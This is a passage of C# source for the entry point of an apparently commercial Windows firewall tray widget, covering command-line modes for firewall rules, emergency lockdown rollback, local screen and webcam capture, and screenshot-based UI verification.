using System;
using System.Collections.Generic;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows;
using System.Windows.Threading;
using WinSecurePC.Core;

[assembly: AssemblyTitle("WinSecurePC Endpoint Firewall & Threat Defense")]
[assembly: AssemblyProduct("WinSecurePC Endpoint Firewall & Threat Defense")]
[assembly: AssemblyCompany("CROW Innovations")]
[assembly: AssemblyVersion("6.6.11.0")]
[assembly: AssemblyFileVersion("6.6.11.0")]
[assembly: AssemblyInformationalVersion("6.6.11")]

namespace WinSecurePC.Widget
{
    internal static class Program
    {
        [DllImport("kernel32.dll")]
        private static extern uint GetCurrentThreadId();

        [DllImport("user32.dll")]
        private static extern IntPtr GetThreadDesktop(uint dwThreadId);

        [DllImport("user32.dll", CharSet = CharSet.Unicode, EntryPoint = "GetUserObjectInformationW")]
        private static extern bool GetUserObjectInformationW(IntPtr hObj, int nIndex, IntPtr pvInfo, int nLength, out int lpnLengthNeeded);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
        private static extern int RegisterApplicationRestart(string pwzCommandline, uint dwFlags);

        [DllImport("kernel32.dll")]
        private static extern int UnregisterApplicationRestart();

        private static readonly object _crashLogLock = new object();

        private static bool IsWpfRenderThreadFailure(Exception ex)
        {
            Exception cur = ex;
            int depth = 0;
            while (cur != null && depth < 8)
            {
                COMException comEx = cur as COMException;
                if (comEx != null && comEx.ErrorCode == unchecked((int)0x88980406))
                {
                    return true; // UCEERR_RENDERTHREADFAILURE (GPU TDR / Direct3D device reset)
                }
                string msg = cur.Message ?? "";
                if (msg.IndexOf("UCEERR_RENDERTHREADFAILURE", StringComparison.OrdinalIgnoreCase) >= 0 ||
                    msg.IndexOf("0x88980406", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    return true;
                }
                cur = cur.InnerException;
                depth++;
            }
            return false;
        }

        private static void RecordUiExceptionSafely(string source, Exception ex)
        {
            if (ex == null) return;
            try
            {
                string localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                if (string.IsNullOrEmpty(localApp)) localApp = Path.GetTempPath();
                string logDir = Path.Combine(localApp, "WinSecurePC", "logs");
                if (!Directory.Exists(logDir)) Directory.CreateDirectory(logDir);
                string logFile = Path.Combine(logDir, "ui-crash-guard.log");

                string entry = string.Format(
                    "[{0:yyyy-MM-dd HH:mm:ss} UTC] [v{1}] [{2}] {3}: {4}{5}{6}{5}",
                    DateTime.UtcNow,
                    AppConstants.Version,
                    source ?? "UI",
                    ex.GetType().FullName,
                    ex.Message,
                    Environment.NewLine,
                    ex.StackTrace ?? "");

                lock (_crashLogLock)
                {
                    if (File.Exists(logFile) && new FileInfo(logFile).Length > 262144)
                    {
                        string bak = logFile + ".1";
                        try { if (File.Exists(bak)) File.Delete(bak); } catch { }
                        try { File.Move(logFile, bak); } catch { }
                    }
                    File.AppendAllText(logFile, entry, Encoding.UTF8);
                }

                // Also forward UI crash diagnostics into winsecurepc-app.log so Settings -> Local Logging shows crashes immediately
                try
                {
                    string shortStack = (ex.StackTrace ?? "").Replace("\r", " ").Replace("\n", " <- ");
                    if (shortStack.Length > 260) shortStack = shortStack.Substring(0, 260) + "…";
                    LocalIpcClient.TrySend(new IpcRequest
                    {
                        Command = "LOG_CLIENT_DIAGNOSTIC",
                        Key = "CRASH",
                        Value = "ui-crash:" + (source ?? "UI"),
                        Extra = string.Format("{0}: {1} | {2}", ex.GetType().Name, ex.Message ?? "", shortStack)
                    }, 400);
                }
                catch { }
            }
            catch { }
        }

        private static string GetCurrentDesktopTag()
        {
            try
            {
                IntPtr hDesk = GetThreadDesktop(GetCurrentThreadId());
                if (hDesk != IntPtr.Zero)
                {
                    const int bufBytes = 512;
                    IntPtr buf = Marshal.AllocHGlobal(bufBytes);
                    try
                    {
                        for (int z = 0; z < bufBytes; z++) Marshal.WriteByte(buf, z, 0);
                        int needed;
                        if (GetUserObjectInformationW(hDesk, 2, buf, bufBytes - 2, out needed))
                        {
                            Marshal.WriteInt16(buf, bufBytes - 2, 0);
                            string rawName = Marshal.PtrToStringUni(buf) ?? "";
                            StringBuilder clean = new StringBuilder(rawName.Length);
                            for (int i = 0; i < rawName.Length && clean.Length < 64; i++)
                            {
                                char ch = rawName[i];
                                if (char.IsLetterOrDigit(ch) || ch == '-' || ch == '_') clean.Append(ch);
                            }
                            if (clean.Length > 0) return clean.ToString();
                        }
                    }
                    finally
                    {
                        Marshal.FreeHGlobal(buf);
                    }
                }
            }
            catch { }
            return "Default";
        }

        [STAThread]
        private static int Main(string[] args)
        {
            bool trayOnlyLaunch = false;
            string verifyScreenshotsDir = null;
            bool verifyQuickV652Only = false;
            bool verifyQuickV653Only = false;
            bool verifyQuickV654Only = false;
            bool verifyQuickV655Only = false;
            bool verifyQuickV660Only = false;
            bool verifyQuickV661Only = false;
            bool verifyQuickV662Only = false;
            bool verifyQuickV663Only = false;
            bool verifyQuickV664Only = false;
            bool verifyQuickV665Only = false;
            bool verifyQuickV666Only = false;
            bool verifyQuickV667Only = false;
            bool verifyQuickV6610Only = false;
            bool verifyQuickV6611Only = false;

            if (args != null)
            {
                for (int i = 0; i < args.Length; i++)
                {
                    if (string.Equals(args[i], "--verify-admin-nonce", StringComparison.OrdinalIgnoreCase) && i + 2 < args.Length)
                    {
                        if (!AdminPrivilegeGuard.IsCurrentProcessElevated()) return 1;
                        string rawStampPath = args[i + 1];
                        string nonce = (args[i + 2] ?? "").Trim();

                        if (string.IsNullOrEmpty(nonce) || nonce.Length > 128) return 1;
                        for (int n = 0; n < nonce.Length; n++)
                        {
                            char nc = nonce[n];
                            bool okNonceChar = (nc >= '0' && nc <= '9') || (nc >= 'a' && nc <= 'f') || (nc >= 'A' && nc <= 'F') || nc == '-';
                            if (!okNonceChar) return 1;
                        }

                        string safeStampPath;
                        string stampErr;
                        if (!InputSecurityGuard.TryValidateSafeLocalOutputFile(
                            rawStampPath,
                            Path.GetTempPath(),
                            new string[] { ".tmp" },
                            out safeStampPath,
                            out stampErr))
                        {
                            return 1;
                        }
                        string stampFile = Path.GetFileName(safeStampPath) ?? "";
                        if (!stampFile.StartsWith("winsecurepc-", StringComparison.OrdinalIgnoreCase))
                        {
                            return 1;
                        }

                        // If WinSecurePCService is running an older build on disk, seamlessly restart it onto the latest binary
                        try
                        {
                            IpcResponse pre = LocalIpcClient.TrySend(new IpcRequest { Command = "GET_SNAPSHOT" }, 600);
                            if (pre != null && pre.Snapshot != null && !string.Equals(pre.Snapshot.ServerVersion, AppConstants.Version, StringComparison.Ordinal))
                            {
                                using (System.ServiceProcess.ServiceController sc = new System.ServiceProcess.ServiceController(AppConstants.ServiceName))
                                {
                                    if (sc.Status == System.ServiceProcess.ServiceControllerStatus.Running)
                                    {
                                        sc.Stop();
                                        sc.WaitForStatus(System.ServiceProcess.ServiceControllerStatus.Stopped, TimeSpan.FromSeconds(8));
                                        sc.Start();
                                        sc.WaitForStatus(System.ServiceProcess.ServiceControllerStatus.Running, TimeSpan.FromSeconds(8));
                                        Thread.Sleep(500);
                                    }
                                }
                            }
                        }
                        catch { }

                        string svcTicket = "";
                        for (int authAttempt = 0; authAttempt < 8; authAttempt++)
                        {
                            IpcResponse authResp = LocalIpcClient.TrySend(new IpcRequest { Command = "AUTH_ADMIN", BoolFlag = true }, 1500);
                            if (authResp != null && authResp.Ok && !string.IsNullOrEmpty(authResp.AdminTicket))
                            {
                                svcTicket = authResp.AdminTicket;
                                break;
                            }
                            if (authResp != null) break;
                            Thread.Sleep(300);
                        }
                        File.WriteAllText(safeStampPath, nonce + "\n" + svcTicket, Encoding.UTF8);
                        return 0;
                    }
                    else if (string.Equals(args[i], "--apply-fw-rule", StringComparison.OrdinalIgnoreCase) && i + 1 < args.Length)
                    {
                        return RunElevatedFirewallCommand(args, i + 1);
                    }
                    else if (string.Equals(args[i], "--unlock-firewall", StringComparison.OrdinalIgnoreCase) ||
                             string.Equals(args[i], "--rollback-lockdown", StringComparison.OrdinalIgnoreCase))
                    {
                        return RunEmergencyLockdownRollbackCli();
                    }
                    else if (string.Equals(args[i], "--capture-once", StringComparison.OrdinalIgnoreCase) && i + 2 < args.Length)
                    {
                        string capMode = (args[i + 1] ?? "").Trim().ToUpperInvariant();
                        string rawOutPng = (args[i + 2] ?? "").Trim();
                        string safeOutPng;
                        string outErr;
                        if (!InputSecurityGuard.TryValidateSafeLocalOutputFile(rawOutPng, null, new string[] { ".png" }, out safeOutPng, out outErr))
                        {
                            return 2;
                        }
                        byte[] capBytes = null;
                        string capLabel = "";
                        string capErr = null;
                        if (capMode == "DESKTOP")
                        {
                            capBytes = DesktopScreenCaptureHelper.TryCaptureEntireDesktopPng(out capLabel, out capErr);
                        }
                        else if (capMode == "WEBCAM")
                        {
                            MediaFoundationWebcamCapture.TryCaptureWebcamPhotoPng(out capBytes, out capLabel, out capErr);
                        }
                        try
                        {
                            string metaTxt = !string.IsNullOrEmpty(capLabel) ? capLabel : (capErr ?? "");
                            File.WriteAllText(safeOutPng + ".txt", metaTxt, Encoding.UTF8);
                            if (capBytes != null && capBytes.Length > 256)
                            {
                                File.WriteAllBytes(safeOutPng, capBytes);
                                return 0;
                            }
                        }
                        catch { }
                        return 1;
                    }
                    else if (string.Equals(args[i], "--startup", StringComparison.OrdinalIgnoreCase) ||
                             string.Equals(args[i], "--tray", StringComparison.OrdinalIgnoreCase))
                    {
                        trayOnlyLaunch = true;
                    }
                    else if ((string.Equals(args[i], "--verify-ui", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v652", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v653", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v654", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v655", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v660", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v661", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v662", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v663", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v664", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v665", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v667", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v668", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v669", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v6610", StringComparison.OrdinalIgnoreCase) ||
                              string.Equals(args[i], "--verify-v6611", StringComparison.OrdinalIgnoreCase)) && i + 1 < args.Length)
                    {
                        verifyQuickV652Only = string.Equals(args[i], "--verify-v652", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV653Only = string.Equals(args[i], "--verify-v653", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV654Only = string.Equals(args[i], "--verify-v654", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV655Only = string.Equals(args[i], "--verify-v655", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV660Only = string.Equals(args[i], "--verify-v660", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV661Only = string.Equals(args[i], "--verify-v661", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV662Only = string.Equals(args[i], "--verify-v662", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV663Only = string.Equals(args[i], "--verify-v663", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV664Only = string.Equals(args[i], "--verify-v664", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV665Only = string.Equals(args[i], "--verify-v665", StringComparison.OrdinalIgnoreCase) ||
                                              string.Equals(args[i], "--verify-v669", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV666Only = string.Equals(args[i], "--verify-v666", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV667Only = string.Equals(args[i], "--verify-v667", StringComparison.OrdinalIgnoreCase) ||
                                              string.Equals(args[i], "--verify-v668", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV6610Only = string.Equals(args[i], "--verify-v6610", StringComparison.OrdinalIgnoreCase);
                        verifyQuickV6611Only = string.Equals(args[i], "--verify-v6611", StringComparison.OrdinalIgnoreCase);
                        string rawVerifyDir = (args[i + 1] ?? "").Trim();
                        string verifyDummyFile = Path.Combine(rawVerifyDir, "verify-check.png");
                        string canonVerifyFile;
                        string verifyErr;
                        if (InputSecurityGuard.TryValidateSafeLocalOutputFile(verifyDummyFile, null, new string[] { ".png" }, out canonVerifyFile, out verifyErr))
                        {
                            verifyScreenshotsDir = Path.GetDirectoryName(canonVerifyFile);
                        }
                        i++;
                    }
                }
            }

            if (!string.IsNullOrEmpty(verifyScreenshotsDir))
            {
                trayOnlyLaunch = false;
            }

            string exeDir = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
            string baseDir = ResolveProjectBaseDir(exeDir);

            // Visual verification mode runs isolated without touching the live tray mutex or user's real settings file
            if (!string.IsNullOrEmpty(verifyScreenshotsDir))
            {
                string tempVerifySettings = Path.Combine(Path.GetTempPath(), "winsecurepc-verify-ui-" + Guid.NewGuid().ToString("N") + ".json");
                UserDisplaySettings.SetCustomSettingsPathForTests(tempVerifySettings);
                DomainInfrastructureResolver.TestResolverOverride = BuildVerifyUiShowcaseInfraProfile;
                try
                {
                    string verifyErrFile = Path.Combine(verifyScreenshotsDir, "_verify-ui-error.txt");
                    try { if (File.Exists(verifyErrFile)) File.Delete(verifyErrFile); } catch { }
                    Application verifyApp = new Application();
                    verifyApp.ShutdownMode = ShutdownMode.OnExplicitShutdown;
                    verifyApp.DispatcherUnhandledException += delegate(object s, DispatcherUnhandledExceptionEventArgs e)
                    {
                        try { File.WriteAllText(verifyErrFile, e.Exception.ToString(), Encoding.UTF8); } catch { }
                        e.Handled = true;
                        Environment.Exit(2);
                    };
                    MainWidgetWindow verifyWin = new MainWidgetWindow(baseDir, false, true);
                    verifyWin.Loaded += delegate
                    {
                        if (verifyQuickV6611Only)
                        {
                            RunQuickV6611VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV6610Only)
                        {
                            RunQuickV6610VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV667Only)
                        {
                            RunQuickV667VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV666Only)
                        {
                            RunQuickV666VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV665Only)
                        {
                            RunQuickV665VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV664Only)
                        {
                            RunQuickV664VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV663Only)
                        {
                            RunQuickV663VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV662Only)
                        {
                            RunQuickV662VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV661Only)
                        {
                            RunQuickV661VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV660Only)
                        {
                            RunQuickV660VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV655Only)
                        {
                            RunQuickV655VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV654Only)
                        {
                            RunQuickV654VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV653Only)
                        {
                            RunQuickV653VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else if (verifyQuickV652Only)
                        {
                            RunQuickV652VisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                        else
                        {
                            RunAutomatedVisualCapture(verifyWin, verifyScreenshotsDir);
                        }
                    };
                    verifyApp.Run(verifyWin);
                    return 0;
                }
                finally
                {
                    DomainInfrastructureResolver.TestResolverOverride = null;
                    try { if (File.Exists(tempVerifySettings)) File.Delete(tempVerifySettings); } catch { }
                    UserDisplaySettings.SetCustomSettingsPathForTests(null);
                }
            }

            string deskTag = GetCurrentDesktopTag();
            // Version-independent desktop lock & wake signal so upgrades never allow duplicate or orphaned System Tray icons
            string mutexName = "Local\\WinSecurePC.DesktopWidget." + deskTag;
            string showEventName = "Local\\WinSecurePC.ShowWidget." + deskTag;

            bool createdNew = true;
            Mutex singleInstance = null;
            try
            {
                System.Security.AccessControl.MutexSecurity mSec = new System.Security.AccessControl.MutexSecurity();
                mSec.AddAccessRule(new System.Security.AccessControl.MutexAccessRule(
                    new System.Security.Principal.SecurityIdentifier(System.Security.Principal.WellKnownSidType.AuthenticatedUserSid, null),
                    System.Security.AccessControl.MutexRights.FullControl,
                    System.Security.AccessControl.AccessControlType.Allow));
                singleInstance = new Mutex(true, mutexName, out createdNew, mSec);
            }
            catch (UnauthorizedAccessException)
            {
                createdNew = false;
            }
            catch
            {
                createdNew = true;
            }

            try
            {
                if (!createdNew)
                {
                    if (!trayOnlyLaunch)
                    {
                        try
                        {
                            EventWaitHandle evt = EventWaitHandle.OpenExisting(showEventName);
                            evt.Set();
                            evt.Dispose();
                            return 0;
                        }
                        catch
                        {
                            // Existing instance was elevated without shared EventWaitHandle ACL; allow read-only viewer window to open!
                        }
                    }
                    else
                    {
                        return 0;
                    }
                }

                EventWaitHandle showSignal = null;
                try
                {
                    System.Security.AccessControl.EventWaitHandleSecurity eSec = new System.Security.AccessControl.EventWaitHandleSecurity();
                    eSec.AddAccessRule(new System.Security.AccessControl.EventWaitHandleAccessRule(
                        new System.Security.Principal.SecurityIdentifier(System.Security.Principal.WellKnownSidType.AuthenticatedUserSid, null),
                        System.Security.AccessControl.EventWaitHandleRights.FullControl,
                        System.Security.AccessControl.AccessControlType.Allow));
                    bool dummyCreated;
                    showSignal = new EventWaitHandle(false, EventResetMode.AutoReset, showEventName, out dummyCreated, eSec);
                }
                catch { }

                try { RegisterApplicationRestart("--tray", 0); } catch { }

                AppDomain.CurrentDomain.UnhandledException += delegate(object s, UnhandledExceptionEventArgs ue)
                {
                    RecordUiExceptionSafely("AppDomain.UnhandledException", ue != null ? ue.ExceptionObject as Exception : null);
                };
                System.Threading.Tasks.TaskScheduler.UnobservedTaskException += delegate(object s, System.Threading.Tasks.UnobservedTaskExceptionEventArgs te)
                {
                    if (te != null)
                    {
                        RecordUiExceptionSafely("TaskScheduler.Unobserved", te.Exception);
                        try { te.SetObserved(); } catch { }
                    }
                };

                Application app = new Application();
                app.ShutdownMode = ShutdownMode.OnExplicitShutdown;
                MainWidgetWindow win = null;
                app.DispatcherUnhandledException += delegate(object s, DispatcherUnhandledExceptionEventArgs de)
                {
                    Exception ex = de != null ? de.Exception : null;
                    RecordUiExceptionSafely("DispatcherUnhandledException", ex);
                    if (IsWpfRenderThreadFailure(ex))
                    {
                        try
                        {
                            System.Windows.Media.RenderOptions.ProcessRenderMode = System.Windows.Interop.RenderMode.SoftwareOnly;
                        }
                        catch { }
                        if (win != null)
                        {
                            try { win.InvalidateVisual(); } catch { }
                        }
                    }
                    if (de != null)
                    {
                        de.Handled = true;
                    }
                    if (win != null)
                    {
                        try { win.EnsureSystemTrayIconAlive(); } catch { }
                    }
                };
                win = new MainWidgetWindow(baseDir, trayOnlyLaunch);

                if (showSignal != null)
                {
                    Thread wakeListener = new Thread(delegate()
                    {
                        while (true)
                        {
                            try
                            {
                                if (showSignal.WaitOne())
                                {
                                    win.Dispatcher.BeginInvoke(new Action(delegate
                                    {
                                        win.RestoreToTaskbarAndActivate();
                                    }));
                                }
                            }
                            catch { break; }
                        }
                    });
                    wakeListener.IsBackground = true;
                    wakeListener.Name = "WinSecurePC.WakeListener";
                    wakeListener.Start();
                }

                if (trayOnlyLaunch)
                {
                    win.EnsureMessageHwndForTray();
                    app.Run();
                    try { UnregisterApplicationRestart(); } catch { }
                    return 0;
                }

                app.Run(win);
                try { UnregisterApplicationRestart(); } catch { }
                return 0;
            }
            finally
            {
                if (singleInstance != null)
                {
                    try { singleInstance.Dispose(); } catch { }
                }
            }
        }

        private static void WaitForServicePipeReady(int maxWaitMs)
        {
            int waited = 0;
            while (waited < maxWaitMs)
            {
                IpcResponse probe = LocalIpcClient.TrySend(new IpcRequest { Command = "GET_SNAPSHOT" }, 220);
                if (probe != null && probe.Snapshot != null)
                {
                    return;
                }
                Thread.Sleep(80);
                waited += 80;
            }
        }

        private static void TryRestartServiceIfOutdatedWhenElevated()
        {
            if (!AdminPrivilegeGuard.IsCurrentProcessElevated()) return;
            try
            {
                IpcResponse pre = LocalIpcClient.TrySend(new IpcRequest { Command = "GET_SNAPSHOT" }, 600);
                if (pre != null && pre.Snapshot != null && !string.Equals(pre.Snapshot.ServerVersion, AppConstants.Version, StringComparison.Ordinal))
                {
                    using (System.ServiceProcess.ServiceController sc = new System.ServiceProcess.ServiceController(AppConstants.ServiceName))
                    {
                        if (sc.Status == System.ServiceProcess.ServiceControllerStatus.Running)
                        {
                            sc.Stop();
                            sc.WaitForStatus(System.ServiceProcess.ServiceControllerStatus.Stopped, TimeSpan.FromSeconds(8));
                            sc.Start();
                            sc.WaitForStatus(System.ServiceProcess.ServiceControllerStatus.Running, TimeSpan.FromSeconds(8));
                            WaitForServicePipeReady(800);
                        }
                    }
                }
            }
            catch { }
        }

        private static int RunElevatedFirewallCommand(string[] args, int startIdx)
        {
            string mode = args[startIdx].ToLowerInvariant();
            bool elev;
            string msg;

            if (mode == "lockdown-on" || mode == "lockdown-off")
            {
                int closed;
                bool engage = (mode == "lockdown-on");
                // 1. Immediately engage/release Windows Defender Firewall rules & active TCP socket termination first (< 0.25s)
                bool okFw = WfpFirewallManager.TrySetWindowsFirewallEmergencyLockdown(engage, out elev, out closed, out msg);
                bool syncedWithService = false;
                string syncedServerVersion = null;
                try
                {
                    for (int attempt = 0; attempt < 3 && !syncedWithService; attempt++)
                    {
                        IpcResponse auth = LocalIpcClient.TrySend(new IpcRequest { Command = "AUTH_ADMIN", BoolFlag = true }, 1200);
                        if (auth != null && auth.Ok && !string.IsNullOrEmpty(auth.AdminTicket))
                        {
                            IpcResponse lockResp = LocalIpcClient.TrySend(new IpcRequest
                            {
                                Command = "SET_EMERGENCY_LOCKDOWN",
                                Key = "SKIP_OS_FW",
                                BoolFlag = engage,
                                AdminTicket = auth.AdminTicket
                            }, 8000);
                            if (lockResp != null && lockResp.Ok)
                            {
                                syncedWithService = true;
                                if (lockResp.Snapshot != null)
                                {
                                    syncedServerVersion = lockResp.Snapshot.ServerVersion;
                                }
                                break;
                            }
                        }
                        Thread.Sleep(150);
                    }
                }
                catch { }

                if (!syncedWithService)
                {
                    try
                    {
                        string exeDir = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
                        string baseDir = ResolveProjectBaseDir(exeDir);
                        using (ConnectionTrackerEngine eng = new ConnectionTrackerEngine(baseDir))
                        {
                            bool dummyElev;
                            string dummyMsg;
                            eng.SetEmergencyLockdown(engage, false, out dummyElev, out dummyMsg);
                        }
                    }
                    catch { }
                }

                // 2. Only if the background service was on an older build version, restart it AFTER policy.json already holds
                // the new EmergencyLockdownActive state so the service boots directly into lockdown without a 19s GeoIP build.
                if (!string.Equals(syncedServerVersion ?? AppConstants.Version, AppConstants.Version, StringComparison.Ordinal))
                {
                    TryRestartServiceIfOutdatedWhenElevated();
                }

                return okFw ? 0 : 1;
            }

            TryRestartServiceIfOutdatedWhenElevated();
            if (mode == "clear")
            {
                return WfpFirewallManager.TryClearWinSecurePcFirewallRules(out elev) ? 0 : 1;
            }
            if (mode == "remove" && startIdx + 1 < args.Length)
            {
                return WfpFirewallManager.TryRemoveWindowsFirewallRuleForIp(args[startIdx + 1], out elev) ? 0 : 1;
            }
            if ((mode == "block" || mode == "allow") && startIdx + 1 < args.Length)
            {
                string ip = args[startIdx + 1];
                string dom = startIdx + 2 < args.Length ? args[startIdx + 2] : "";
                string proc = startIdx + 3 < args.Length ? args[startIdx + 3] : "";
                return WfpFirewallManager.TrySyncWindowsFirewallRule(ip, mode == "block", dom, proc, out elev, out msg) ? 0 : 1;
            }
            return 1;
        }

        private static int RunEmergencyLockdownRollbackCli()
        {
            bool elev;
            int closed;
            string msg;
            bool fwRemoved = WfpFirewallManager.TrySetWindowsFirewallEmergencyLockdown(false, out elev, out closed, out msg);
            bool handledViaService = false;

            try
            {
                if (AdminPrivilegeGuard.IsCurrentProcessElevated())
                {
                    IpcResponse auth = LocalIpcClient.TrySend(new IpcRequest { Command = "AUTH_ADMIN", BoolFlag = true }, 1500);
                    if (auth != null && auth.Ok && !string.IsNullOrEmpty(auth.AdminTicket))
                    {
                        IpcResponse unlocked = LocalIpcClient.TrySend(new IpcRequest
                        {
                            Command = "SET_EMERGENCY_LOCKDOWN",
                            Key = "SKIP_OS_FW",
                            BoolFlag = false,
                            AdminTicket = auth.AdminTicket
                        }, 8000);
                        handledViaService = (unlocked != null && unlocked.Ok);
                    }
                }
            }
            catch { }

            if (!handledViaService)
            {
                try
                {
                    string exeDir = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
                    string baseDir = ResolveProjectBaseDir(exeDir);
                    using (ConnectionTrackerEngine eng = new ConnectionTrackerEngine(baseDir))
                    {
                        bool dummyElev;
                        string dummyMsg;
                        eng.SetEmergencyLockdown(false, false, out dummyElev, out dummyMsg);
                    }
                }
                catch { }
            }

            return fwRemoved ? 0 : (elev ? 2 : 1);
        }

        private static void RunQuickV653VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            // Add a South Korea (KR) connection to verify real KR Taeguk + trigram flag across tables, world globe, and tracking cards!
            showcase.ActiveConnections.Insert(0, new ConnectionRecord
            {
                DateTimeLocal = DateTime.Now.ToString("yyyy-MM-dd") + " 17:38:09",
                TimestampLocal = "17:38:09",
                TimestampUtcIso = DateTime.UtcNow.ToString("o"),
                Direction = "OUT",
                Protocol = "TCP",
                ServiceLabel = "HTTPS (443)",
                SourceEndpoint = "192.0.2.25:54322",
                DestinationEndpoint = "198.51.100.74:443",
                RemoteIp = "198.51.100.74",
                RemotePort = 443,
                Domain = "portal.seoul-cloud.example.kr",
                DomainDisplay = "portal.seoul-cloud.example.kr",
                CanViewCert = true,
                CertStatus = "OK",
                TlsCertBadge = "OK · DigiCert",
                TlsCertDetail = "OK · DigiCert — VERIFIED OK — Verify return code: 0 (ok)",
                CountryCode = "KR",
                CountryName = "South Korea",
                RegionBadge = "APAC",
                ProviderOrg = "Seoul Cloud Edge",
                Reason = "Operator Allowlist (KR)",
                ProcessId = 6388,
                ProcessDisplay = "msedge.exe",
                SignatureBadge = "Signed",
                State = "ESTABLISHED",
                InterfaceName = "Ethernet",
                FirewallProfile = "Private",
                Verdict = "LOGGED",
                ShowBlockButton = true,
                ShowAllowButton = false
            });

            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 18, 0, 35, 0, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);
            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    }
                    // 1) Dashboard 3D World Globe rotated to East Asia with South Korea (KR) real flag callout open!
                    win.SelectTab(13);
                    if (win.ExecutiveDashboardWorkspace != null && win.ExecutiveDashboardWorkspace.WorldGlobeForVerify != null)
                    {
                        win.ExecutiveDashboardWorkspace.WorldGlobeForVerify.RotateByDegrees(185.0, 12.0);
                        win.ExecutiveDashboardWorkspace.WorldGlobeForVerify.SelectCountryForInspection("KR", true);
                    }
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "90-v653-world-globe-real-kr-flag.png"));
                    // 2) Live Connections table showing real country flags to the left of full country names (South Korea, Germany, United States, Canada, United Kingdom, Australia)
                    win.SelectTab(0);
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "91-v653-live-table-real-country-flags.png"));
                    // 3) Analyst System Tracking Map Cards showing 'Country: [Real Flag] South Korea' on Website & Network Connection cards!
                    ProcessForensicReport krRep = new ProcessForensicReport
                    {
                        ProcessId = 6388,
                        ParentProcessId = 4120,
                        ParentProcessDisplay = "explorer.exe (PID 4120)",
                        ProcessName = "msedge.exe",
                        ProcessStatus = "Running",
                        ExecutablePath = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
                        ExecutableExists = true,
                        SignatureSummary = "Signed · Microsoft Corporation"
                    };
